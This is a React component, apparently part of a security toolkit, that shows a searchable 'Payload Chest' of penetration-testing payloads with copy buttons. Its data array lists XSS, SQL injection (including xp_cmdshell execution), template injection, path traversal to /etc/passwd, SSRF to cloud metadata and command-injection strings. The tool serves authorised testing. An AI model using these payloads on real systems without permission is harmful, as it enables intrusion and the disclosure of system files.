import { useState } from 'react';
import { Search, Copy, Check, FileJson, AlertTriangle, Code, Terminal, Database, FolderOpen, Globe, Archive } from 'lucide-react';

type PayloadCategory = 'XSS' | 'SQLi' | 'SSTI' | 'LFI' | 'SSRF' | 'Command Injection';

interface PayloadInfo {
    category: PayloadCategory;
    content: string;
    description: string;
}

const PAYLOAD_DATABASE: PayloadInfo[] = [
    // XSS
    { category: 'XSS', content: '<script>alert(1)</script>', description: 'Basic alert' },
    { category: 'XSS', content: '"><svg/onload=alert(1)>', description: 'Break out of attribute' },
    { category: 'XSS', content: 'java%0ascript:alert(1)', description: 'Bypass basic WAF filters' },
    { category: 'XSS', content: '<iframe src="javascript:alert(1)">', description: 'Iframe injection' },
    
    // SQLi
    { category: 'SQLi', content: "' OR '1'='1", description: 'Classic Authentication Bypass' },
    { category: 'SQLi', content: "admin' -- -", description: 'Admin login bypass (MySQL)' },
    { category: 'SQLi', content: "'; EXEC xp_cmdshell('dir');--", description: 'Command execution (MSSQL)' },
    { category: 'SQLi', content: "' UNION SELECT 1,2,database()--", description: 'Union based extract' },

    // SSTI
    { category: 'SSTI', content: '{{7*7}}', description: 'Jinja2 / Twig evaluation test' },
    { category: 'SSTI', content: '${7*7}', description: 'Freemarker / Velocity evaluation test' },
    { category: 'SSTI', content: '<%= 7*7 %>', description: 'ERB evaluation test' },

    // LFI
    { category: 'LFI', content: '../../../../../../../../etc/passwd', description: 'Linux basic traversal' },
    { category: 'LFI', content: '..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd', description: 'URL Encoded traversal' },
    { category: 'LFI', content: 'php://filter/convert.base64-encode/resource=index.php', description: 'PHP Source Code Disclosure' },

    // SSRF
    { category: 'SSRF', content: 'http://169.254.169.254/latest/meta-data/', description: 'AWS Metadata endpoint' },
    { category: 'SSRF', content: 'http://localhost:22', description: 'Internal port scan' },
    { category: 'SSRF', content: 'http://127.0.0.1:6379', description: 'Redis interaction' },

    // Command Injection
    { category: 'Command Injection', content: '; id', description: 'Basic command chain' },
    { category: 'Command Injection', content: '| whoami', description: 'Pipe execution' },
    { category: 'Command Injection', content: '$(whoami)', description: 'Command substitution' },
    { category: 'Command Injection', content: '`id`', description: 'Backtick execution' },
];

export const PayloadChest = () => {
    const [search, setSearch] = useState('');
    const [activeCategory, setActiveCategory] = useState<PayloadCategory | 'ALL'>('ALL');
    const [copiedContent, setCopiedContent] = useState<string | null>(null);

    const categories: (PayloadCategory | 'ALL')[] = ['ALL', 'XSS', 'SQLi', 'SSTI', 'LFI', 'SSRF', 'Command Injection'];

    const filteredPayloads = PAYLOAD_DATABASE.filter(p => {
        const matchesSearch = p.content.toLowerCase().includes(search.toLowerCase()) || p.description.toLowerCase().includes(search.toLowerCase());
        const matchesCategory = activeCategory === 'ALL' || p.category === activeCategory;
        return matchesSearch && matchesCategory;
    });

    const handleCopy = (content: string) => {
        navigator.clipboard.writeText(content);
        setCopiedContent(content);
        setTimeout(() => setCopiedContent(null), 2000);
    };

    const getIconForCategory = (cat: PayloadCategory) => {
        switch (cat) {
            case 'XSS': return <Code size={14} className="text-blue-400" />;
            case 'SQLi': return <Database size={14} className="text-orange-400" />;
            case 'SSTI': return <FileJson size={14} className="text-purple-400" />;
            case 'LFI': return <FolderOpen size={14} className="text-yellow-400" />;
            case 'SSRF': return <Globe size={14} className="text-emerald-400" />;
            case 'Command Injection': return <Terminal size={14} className="text-red-400" />;
            default: return <AlertTriangle size={14} />;
        }
    };

    return (
        <div className="h-[600px] flex flex-col gap-4 overflow-hidden -m-4 p-4 bg-[var(--bg-root)]">
            <div className="flex items-center justify-between">
                <div>
                    <h2 className="text-lg font-bold text-white flex items-center gap-2">
                        <Archive className="text-indigo-400" size={20} />
                        Payload Chest
                    </h2>
                    <p className="text-xs text-gray-400 mt-1">A curated collection of penetration testing payloads.</p>
                </div>
            </div>

            <div className="flex gap-2">
                <div className="relative flex-1">
                    <Search className="absolute left-3 top-2.5 text-gray-500" size={16} />
                    <input
                        type="text"
                        placeholder="Search payloads by content or description..."
                        className="w-full bg-slate-900 border border-white/10 text-white text-sm rounded-lg pl-9 pr-4 py-2 focus:border-indigo-500 outline-none"
                        value={search}
                        onChange={(e) => setSearch(e.target.value)}
                    />
                </div>
            </div>

            <div className="flex gap-2 pb-2 overflow-x-auto no-scrollbar scrollbar-hide">
                {categories.map(cat => (
                    <button
                        key={cat}
                        onClick={() => setActiveCategory(cat)}
                        className={`px-3 py-1.5 rounded-full text-[11px] font-bold whitespace-nowrap transition-colors ${activeCategory === cat ? 'bg-indigo-600 text-white' : 'bg-white/5 text-gray-400 hover:text-white hover:bg-white/10'}`}
                    >
                        {cat}
                    </button>
                ))}
            </div>

            <div className="flex-1 overflow-y-auto space-y-2 pr-1 custom-scrollbar">
                {filteredPayloads.length === 0 ? (
                    <div className="text-center py-12 text-gray-500">
                        <AlertTriangle size={32} className="mx-auto mb-2 opacity-50" />
                        <p>No payloads match your search criteria.</p>
                    </div>
                ) : (
                    filteredPayloads.map((p, idx) => (
                        <div key={idx} className="ui-card p-3 group hover:border-indigo-500/30 transition-colors flex items-center justify-between">
                            <div className="flex-1 overflow-hidden pr-4">
                                <div className="flex items-center gap-2 mb-1.5">
                                    <span className="px-1.5 py-0.5 rounded text-[9px] font-bold bg-white/5 text-gray-300 font-mono tracking-wider flex items-center gap-1">
                                        {/* @ts-ignore */}
                                        {getIconForCategory(p.category)} {p.category}
                                    </span>
                                    <span className="text-xs text-gray-400 truncate">{p.description}</span>
                                </div>
                                <code className="block w-full font-mono text-xs text-green-400 bg-black/40 px-2 py-1.5 rounded overflow-x-auto whitespace-nowrap custom-scrollbar pb-2">
                                    {p.content}
                                </code>
                            </div>
                            
                            <button
                                onClick={() => handleCopy(p.content)}
                                className={`shrink-0 p-2.5 rounded-lg transition-all ${copiedContent === p.content ? 'bg-green-500/20 text-green-400 border border-green-500/30 scale-105' : 'bg-white/5 text-gray-400 hover:text-white border border-transparent hover:border-white/10'}`}
                                title="Copy to clipboard"
                            >
                                {copiedContent === p.content ? <Check size={16} /> : <Copy size={16} />}
                            </button>
                        </div>
                    ))
                )}
            </div>
        </div>
    );
};
